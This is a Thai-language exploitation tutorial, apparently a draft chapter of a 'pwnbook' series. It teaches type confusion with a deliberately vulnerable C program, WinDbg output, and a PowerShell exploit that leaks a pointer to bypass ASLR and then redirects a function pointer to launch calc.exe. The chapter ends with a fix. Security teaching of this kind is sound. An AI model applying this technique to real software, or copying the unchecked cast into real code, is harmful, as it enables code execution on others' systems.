---
title: Type Confusion
order: 50
draft: true
description: memory ก้อนเดียวกัน แต่โปรแกรมเข้าใจผิดว่าเป็นของอีกชนิดนึง ไม่ต้อง overflow ไม่ต้อง free อะไรเลย
cover: /images/pwnbook/windows/heap-based/type-confusion/cover.png
downloads:
  - name: win-type-confusion.zip
    url: /downloads/pwnbook/windows/win-type-confusion.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

ในบท [Use After Free](/pwnbook/windows/heap-based/use-after-free/) เราทำให้โปรแกรมมอง memory ก้อนเดียวเป็นของ 2 อย่างพร้อมกัน (`pet` กับ `note`) โดยอาศัยการ `free` แล้วขอใหม่

แต่บางทีเราไม่ต้องลำบากขนาดนั้นเลยครับ ถ้าโปรแกรม **เข้าใจผิดเอง** ว่า object ตัวนี้เป็นชนิดไหน

ช่องโหว่แบบนี้เรียกว่า **`Type Confusion`** ครับ โปรแกรมมี object ชนิด A อยู่ในมือ แต่ดันเอาไปใช้เหมือนเป็นชนิด B

> 🤔 แล้วมันอันตรายตรงไหน ?

เพราะว่าสำหรับคอมพิวเตอร์ object ก็คือ bytes ก้อนนึงเท่านั้นครับ "ชนิด" เป็นแค่ข้อตกลงว่า **offset ไหนหมายถึงอะไร** ถ้าอ่านด้วยข้อตกลงผิดชุด ตัวเลขธรรมดา ๆ ก็กลายเป็น pointer ได้ และ pointer ก็กลายเป็นตัวเลขที่ print ออกมาได้

----
# โจทย์

```c {9-13,15-18,62,63,68,69}
// tc.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

enum { T_PET = 1, T_NUM = 2 };

typedef struct Pet {
    int type;                           // +0x00
    void (*speak)(struct Pet *self);    // +0x08
    char name[16];                      // +0x10
} Pet;

typedef struct Num {
    int type;                           // +0x00
    unsigned long long value;           // +0x08
} Num;

void *objs[8];
int count = 0;

void meow(Pet *self) { printf("%s: meow~\n", self->name); }

void win(Pet *self) {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    int c, i;
    Pet *p;
    Num *n;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !freopen(argv[1], "rb", stdin)) {
        puts("usage: tc.exe <file>");
        return 1;
    }

    while ((c = getchar()) != EOF && count < 8) {
        switch (c) {
        case 'p':                                   // new pet
            p = calloc(1, sizeof(Pet));
            p->type = T_PET;
            p->speak = meow;
            fread(p->name, 1, 15, stdin);
            printf("[%d] pet \"%s\"\n", count, p->name);
            objs[count++] = p;
            break;
        case 'n':                                   // new number
            n = calloc(1, sizeof(Num));
            n->type = T_NUM;
            fread(&n->value, 1, 8, stdin);
            printf("[%d] number\n", count);
            objs[count++] = n;
            break;
        case 's':                                   // speak <index>
            i = getchar();
            if (i < 0 || i >= count) break;
            p = (Pet *)objs[i];                     // [1] ไม่เช็ค type ว่าเป็น Pet จริงไหม
            p->speak(p);
            break;
        case 'v':                                   // value <index>
            i = getchar();
            if (i < 0 || i >= count) break;
            n = (Num *)objs[i];                     // [2] ไม่เช็ค type ว่าเป็น Num จริงไหม
            printf("value of [%d] = 0x%llx\n", i, n->value);
            break;
        }
    }
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi tc.c /Fe:tc.exe /link /DEBUG
```

รอบนี้ **`ASLR` เปิดอยู่** นะครับ ไม่มี `/DYNAMICBASE:NO` แล้ว เดี๋ยวจะได้เห็นว่า `Type Confusion` ตัวเดียวจัดการได้ทั้งหมด

โปรแกรมเก็บ object ได้ 2 ชนิดไว้ใน array `objs` ตัวเดียวกัน

| คำสั่ง | ทำอะไร |
|:---|:---|
| `p` | สร้าง `Pet` (มี function pointer `speak`) |
| `n` | สร้าง `Num` (มีตัวเลข `value` 8 bytes ที่เรากำหนดเอง) |
| `s <index>` | เรียก `speak` ของ object ตัวที่ `index` |
| `v <index>` | print `value` ของ object ตัวที่ `index` |

ใช้งานปกติก็จะเป็นแบบนี้ครับ

```text title="PowerShell"
PS C:\pwn> .\tc.exe tc_ok.bin
[0] pet "mochi"
[1] number
mochi: meow~
value of [1] = 0x539
```

object ทุกตัวมี field `type` บอกไว้ว่าตัวเองเป็นชนิดไหน (`T_PET` หรือ `T_NUM`) แต่ดูที่ `[1]` กับ `[2]` ครับ คำสั่ง `s` กับ `v` **ไม่เคยเช็ค `type` เลย** มัน cast เป็นชนิดที่ตัวเองอยากได้แล้วใช้ทันที

# สอง struct วางซ้อนกัน

```stack tab="มองเป็น Pet" title="Pet"
+0x00 | type
! +0x08 | speak | function pointer
+0x10 | name[16]
```
```stack tab="มองเป็น Num" title="Num"
+0x00 | type
! +0x08 | value | ตัวเลขที่เรากำหนดเอง
```

ที่ offset `+0x08` นี่แหละครับจุดสำคัญ

- สำหรับ `Pet` มันคือ **function pointer** ที่โปรแกรมจะกระโดดไป
- สำหรับ `Num` มันคือ **ตัวเลข** ที่เราใส่เองได้ และ โปรแกรม print ออกมาให้ดูได้

เพราะฉะนั้นแล้วเราได้ของดีมา 2 อย่างเลย

| สั่งอะไร | เกิดอะไรขึ้น | ได้อะไร |
|:---|:---|:---|
| `v` กับ `Pet` | อ่าน `speak` ออกมาเป็นตัวเลข | **leak address** ของ `meow` → Bypass `ASLR` |
| `s` กับ `Num` | เอา `value` ของเราไปเรียกเป็น function | **คุม `rip`** |

# ขั้นที่ 1: อ่าน Pet แบบ Num

สร้าง `Pet` หนึ่งตัว แล้วสั่ง `v 0`

```text
[0] pet "mochi"
value of [0] = 0x7ff77a4c1000
```

`0x7ff77a4c1000` ไม่ใช่ตัวเลขอะไรหรอกครับ มันคือ `pet->speak` หรือ address ของ `meow` นั่นเอง

```text title="WinDbg"
0:000> ? tc!meow - tc
Evaluate expression: 4096 = 00000000`00001000
0:000> ? tc!win - tc
Evaluate expression: 4144 = 00000000`00001030
```

```text
base = leak - 0x1000
win  = base + 0x1030
```

และ จากบท [ASLR Bypass](/pwnbook/windows/stack-based/aslr-bypass/) Base ของ `.exe` จะไม่เปลี่ยนจนกว่าจะ reboot เราเลยเอาไปใช้ในการรันรอบถัดไปได้เลย

# ขั้นที่ 2: เรียก Num แบบ Pet

รอบนี้สร้าง `Num` ที่มี `value` เป็น address ของ `win` แล้วสั่ง `s 0`

```flow title="โปรแกรมเห็นอะไร"
n | objs[0] = Num { type = 2, value = &win }
* s 0 | p = (Pet *)objs[0] | ไม่เช็คว่า `type` เป็น `T_PET` ไหม
! p->speak(p) | อ่าน +0x08 ซึ่งก็คือ `value` ของเรา
+ win() | 🎉
```

![windbg](/images/pwnbook/windows/heap-based/type-confusion/tc-windbg.png "object ตัวเดียวกัน ดูด้วย `dt` สองแบบ")

รูปนี้ผมสั่ง `dt` กับ `objs[0]` ตัวเดียวกันสองรอบครับ

- ดูแบบ `Num` → `type = 2` และ `value = 0x00007ff77a4c1030` เป็นแค่ตัวเลขตัวนึง
- ดูแบบ `Pet` → `type` ก็ยังเป็น `2` (ซึ่งบอกอยู่ชัด ๆ ว่ามันไม่ใช่ `Pet`!) แต่ `speak` กลายเป็น **`tc!win`**

bytes ชุดเดียวกันเป๊ะ ต่างกันแค่ว่าเรามองมันเป็นอะไรครับ

# Exploit

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }
function ascii($s) { [Text.Encoding]::ASCII.GetBytes($s) }

# [1] รอบแรก: สร้าง Pet แล้วสั่งให้อ่านมันแบบ Num -> ได้ address ของ meow
[byte[]]$cmds = @()
$cmds += ascii ("p" + "mochi".PadRight(15, [char]0))
$cmds += ascii "v"
$cmds += [byte]0                                # index 0
[IO.File]::WriteAllBytes("C:\pwn\tc_leak.bin", [byte[]]$cmds)

$out  = (& C:\pwn\tc.exe C:\pwn\tc_leak.bin)[1]         # "value of [0] = 0x7ff6..."
$meow = [Convert]::ToInt64($out.Split("=")[1].Trim().Substring(2), 16)
$base = $meow - 0x1000
$win  = $base + 0x1030
"meow = 0x{0:x}" -f $meow
"base = 0x{0:x}" -f $base
"win  = 0x{0:x}" -f $win

# [2] รอบสอง: สร้าง Num ที่มีค่าเป็น address ของ win แล้วสั่งให้มัน speak แบบ Pet
[byte[]]$cmds = @()
$cmds += ascii "n"
$cmds += p64 $win
$cmds += ascii "s"
$cmds += [byte]0                                # index 0
[IO.File]::WriteAllBytes("C:\pwn\tc.bin", [byte[]]$cmds)
C:\pwn\tc.exe C:\pwn\tc.bin
```

![calc](/images/pwnbook/windows/heap-based/type-confusion/tc-calc.png "leak ด้วย `v` แล้วเรียก `win` ด้วย `s`")

`you win!` ครับ ^^ ทั้ง ๆ ที่ `ASLR` เปิดอยู่ และ เราไม่ได้ overflow, ไม่ได้ `free` อะไรเลยสักครั้ง

> [!IMPORTANT] ทำไม Type Confusion ถึงน่ากลัว
> - **ไม่มี memory พังเลย** ทุก byte ถูกเขียนลงในที่ที่ถูกต้องตามขอบเขต `Stack Cookie` และ Mitigation ของ Heap ทั้งหมดไม่ได้ช่วยอะไร
> - **แม่น 100%** ไม่ต้องจัด Heap ไม่ต้องลุ้นว่า chunk จะมาอยู่ติดกันไหม
> - **มักได้ทั้งอ่านและเขียน** จากช่องโหว่เดียว เหมือนที่เราได้ทั้ง leak และ คุม `rip`

# ในโลกจริง

โจทย์ของเราใช้ `type` field กับการ cast แบบ C ธรรมดา แต่ในโปรแกรมจริง `Type Confusion` มักจะมาในรูปแบบพวกนี้ครับ

| รูปแบบ | เกิดจากอะไร |
|:---|:---|
| **C++ `static_cast`** | cast จาก class แม่ไปเป็น class ลูกผิดตัว compiler ไม่เช็คให้ตอนรัน (ต่างจาก `dynamic_cast`) แล้ว `vtable` ของ object ก็ถูกอ่านผิดตำแหน่ง |
| **`union` / tagged value** | เก็บหลายชนิดไว้ในที่เดียวกันแล้วเช็ค tag ไม่ครบทุกทาง เจอบ่อยใน interpreter ของภาษา script |
| **JavaScript Engine (JIT)** | compiler คิดว่าตัวแปรเป็นตัวเลข แต่ตอนรันจริงมันกลายเป็น object ไปแล้ว ช่องโหว่ของ Browser จำนวนมากเป็นแบบนี้ |
| **`COM` / `VARIANT` บน Windows** | `VARIANT` เป็น struct ที่มี field `vt` บอกชนิด ถ้าโค้ดเชื่อ `vt` ผิด หรือ ไม่เช็คเลย ก็เป็นเรื่องเดียวกับโจทย์ของเราเป๊ะ |

# วิธีป้องกัน

```c
p = (Pet *)objs[i];
if (p->type != T_PET) break;    // เช็คก่อนใช้ทุกครั้ง
p->speak(p);
```

ไฟล์ทั้งหมดอยู่ใน `win-type-confusion.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
